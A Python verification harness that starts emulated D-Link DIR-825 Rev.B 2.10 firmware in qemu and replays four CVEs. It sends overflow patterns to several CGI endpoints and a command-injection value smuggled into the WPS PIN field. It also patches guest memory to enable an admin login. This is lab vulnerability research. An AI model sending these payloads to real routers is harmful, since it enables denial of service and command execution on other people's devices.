"""Reusable DIR-825 Rev.B 2.10 live scenarios.

The four reviewed CVE paths need two things that the generic HTTP runner does
not model: a request-triggered follow-up page GET, and a test-harness repair
for the empty 17-byte client key used by DIR-825's loginList.

This module is deliberately firmware-scoped.  It starts a fresh qemu session
for every scenario, optionally repairs the key and logs in as admin, then
records a small evidence dictionary.  It is a live verification adapter, not
an exploit framework and not a planner recipe selector by itself.
"""
from __future__ import annotations

import argparse
import base64
import json
import urllib.parse
from pathlib import Path

from mango.dynamic import dynamic_runner

TARGET = "D-Link DIR-825 Rev.B 2.10"
BINARY_SHA256 = "6e6b2590d291be3c0cadea95e2dd82ee0b28c7e0c9802511bda970f5d97c508f"
AUTH_KEY_ADDRESS = 0x100875E0
AUTH_KEY_VALUE = b"00:11:22:33:44:55"
BIAS_ANCHOR_ADDRESS = 0x4628E0
BIAS_ANCHOR = b"switch_language.cgi*"
SWITCH_PATTERN = (
    "aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaau"
    "aaavaaawaaaxaaayaaazaabbaabcaabdaabeaabfaabgaabhaabiaabjaabkaablaabmaabnaaboaabpa"
    "abqaabraabsaabtaabuaabvaabwaabxaabyaabzaacbaaccaacdaaceaacfaacgaachaaciaacjaackaac"
    "laacmaacnaa"
)
SENDLOG_MARKER = "/tmp/dir825_set_sta_pwn"


def _runtime(binary, rootfs):
    runtime = dynamic_runner.find_runtime("mips", rootfs, binary)
    if not runtime:
        raise RuntimeError("DIR-825 qemu-mips runtime is unavailable")
    return runtime


def _reset_nvram(rootfs):
    root = Path(rootfs)
    default = root / "etc" / "nvram.default"
    target = root / "var" / "etc" / "nvram.conf"
    if not default.is_file():
        raise RuntimeError(f"missing vendor nvram default: {default}")
    target.parent.mkdir(parents=True, exist_ok=True)
    target.write_bytes(default.read_bytes())


def _qemu_bias(pid):
    """Locate qemu's guest memory bias from the known HTTP-string anchor."""
    maps = []
    with open(f"/proc/{pid}/maps", encoding="utf-8") as stream:
        for line in stream:
            fields = line.split()
            start, end = (int(part, 16) for part in fields[0].split("-"))
            maps.append((start, end, fields[1]))
    with open(f"/proc/{pid}/mem", "rb", 0) as memory:
        for start, end, perms in maps:
            if "r" not in perms or end - start > 200 * 1024 * 1024:
                continue
            try:
                memory.seek(start)
                data = memory.read(end - start)
            except OSError:
                continue
            at = data.find(BIAS_ANCHOR)
            if at >= 0:
                return start + at - BIAS_ANCHOR_ADDRESS
    raise RuntimeError("could not find DIR-825 guest-memory anchor")


def patch_auth_key(pid):
    """Fill the empty 17-byte con_info key; this is a harness repair only."""
    bias = _qemu_bias(pid)
    memory_path = f"/proc/{pid}/mem"
    with open(memory_path, "r+b", 0) as memory:
        address = bias + AUTH_KEY_ADDRESS
        memory.seek(address)
        before = memory.read(17)
        memory.seek(address)
        memory.write(AUTH_KEY_VALUE)
        memory.flush()
        memory.seek(address)
        after = memory.read(17)
    if after != AUTH_KEY_VALUE:
        raise RuntimeError("failed to write DIR-825 auth key")
    return {"kind": "dir825_auth_key_patch", "address": hex(AUTH_KEY_ADDRESS),
            "before_hex": before.hex(), "after": after.decode("ascii")}


def _form(session, path, fields, timeout):
    body = urllib.parse.urlencode(fields)
    request = {
        "method": "POST", "path": path,
        "headers": {
            "Host": f"{session.host}:{session.port}",
            "Content-Type": "application/x-www-form-urlencoded",
            "Content-Length": str(len(body)), "Connection": "close",
        },
        "body": body,
    }
    return session.request(request, timeout=timeout)


def _get(session, path, timeout):
    return session.request({
        "method": "GET", "path": path,
        "headers": {"Host": f"{session.host}:{session.port}",
                    "Connection": "close"},
        "body": "",
    }, timeout=timeout)


def _login(session, timeout):
    result = _form(session, "/login.cgi", {
        "html_response_page": "login.asp",
        "login_name": base64.b64encode(b"admin").decode("ascii"),
        "login_pass": "", "graph_id": "", "alert_id": "0",
        "graph_code": "", "login": "",
    }, timeout)
    if "index.asp" not in (result.get("resp") or ""):
        raise RuntimeError("DIR-825 admin login did not reach index.asp")
    return result


def _scenario_7206(session, timeout, rootfs):
    first = _form(session, "/switch_language.cgi", {
        "html_response_lang": "login.asp", "language": SWITCH_PATTERN,
        "site": "es",
    }, timeout)
    second = _get(session, f"/lang_{SWITCH_PATTERN}.js", timeout)
    return {"steps": [first, second], "status": second.get("status"),
            "signal": second.get("signal"), "expected": "crash"}


def _scenario_10666(session, timeout, rootfs):
    result = _form(session, "/apply.cgi", {
        "html_response_page": "index.asp",
        "html_response_return_page": "index.asp",
        "reboot_type": "none", "page_type": "normal",
        "countdown_time": "A" * 1500,
    }, timeout)
    return {"steps": [result], "status": result.get("status"),
            "signal": result.get("signal"), "expected": "crash"}


def _scenario_8949(session, timeout, rootfs):
    first = _form(session, "/ping_response.cgi", {
        "html_response_page": "tools_vct.asp",
        "html_response_return_page": "tools_vct.asp",
        "ping_ipaddr": SWITCH_PATTERN, "ping": "Ping",
    }, timeout)
    second = _get(session, "/tools_vct.asp", timeout)
    return {"steps": [first, second], "status": second.get("status"),
            "signal": second.get("signal"), "expected": "crash"}


def _scenario_10213(session, timeout, rootfs):
    marker = Path(rootfs) / "tmp" / Path(SENDLOG_MARKER).name
    try:
        marker.unlink()
    except OSError:
        pass
    payload = "0';echo PWNED > " + SENDLOG_MARKER + ";#"
    result = _form(session, "/set_sta_enrollee_pin.cgi", {
        "html_response_page": "index.asp",
        "wps_sta_enrollee_pin": payload,
    }, timeout)
    hit = marker.is_file()
    return {"steps": [result], "status": "exec-confirmed" if hit else "no-crash",
            "marker_hit": hit,
            "marker_content": marker.read_text(errors="replace") if hit else "",
            "expected": "marker"}


SCENARIOS = {
    "cve-2025-7206": {
        "cve": "CVE-2025-7206", "auth": False, "run": _scenario_7206},
    "cve-2025-10666": {
        "cve": "CVE-2025-10666", "auth": True, "run": _scenario_10666},
    "cve-2025-8949": {
        "cve": "CVE-2025-8949", "auth": True, "run": _scenario_8949},
    "cve-2020-10213": {
        "cve": "CVE-2020-10213", "auth": True, "run": _scenario_10213},
}


def _pass(name, result):
    if name == "cve-2020-10213":
        return result.get("marker_hit") is True
    return result.get("status") == "crash"


def run_scenario(name, *, binary, rootfs, host="192.168.0.1", port=80,
                 timeout=8.0, log=print):
    spec = SCENARIOS[name]
    _reset_nvram(rootfs)
    runtime = _runtime(binary, rootfs)
    session = dynamic_runner.ServiceSession(
        runtime, port=port, ready_timeout=10.0, host=host,
        bootstrap_path="/", log=log)
    if not session.start():
        raise RuntimeError(session.error)
    records = []
    try:
        if spec["auth"]:
            records.append(patch_auth_key(session.proc.pid))
            _login(session, timeout)
        result = spec["run"](session, timeout, rootfs)
    finally:
        session.stop()
    result["scenario"] = name
    result["cve"] = spec["cve"]
    result["passed"] = _pass(name, result)
    result["auth_harness"] = records
    return result


def run_all(*, binary, rootfs, host="192.168.0.1", port=80,
            timeout=8.0, log=print):
    """Run all four reviewed scenarios, each with a fresh service process."""
    results = {}
    for name in SCENARIOS:
        log(f"[dir825-scenario] {name}")
        results[name] = run_scenario(
            name, binary=binary, rootfs=rootfs, host=host, port=port,
            timeout=timeout, log=log)
    return {
        "schema": "mango-dir825-live-scenarios/1",
        "target": TARGET,
        "binary_sha256": BINARY_SHA256,
        "harness_note": "The auth key patch is a test-harness repair for the "
                        "empty qemu client key, not an exploit.",
        "all_passed": all(item.get("passed") for item in results.values()),
        "scenarios": results,
    }


def main(argv=None):
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("--binary", required=True)
    parser.add_argument("--rootfs", required=True)
    parser.add_argument("--host", default="192.168.0.1")
    parser.add_argument("--port", type=int, default=80)
    parser.add_argument("--timeout", type=float, default=8.0)
    args = parser.parse_args(argv)
    result = run_all(
        binary=args.binary, rootfs=args.rootfs, host=args.host,
        port=args.port, timeout=args.timeout)
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0 if result["all_passed"] else 1


if __name__ == "__main__":
    raise SystemExit(main())
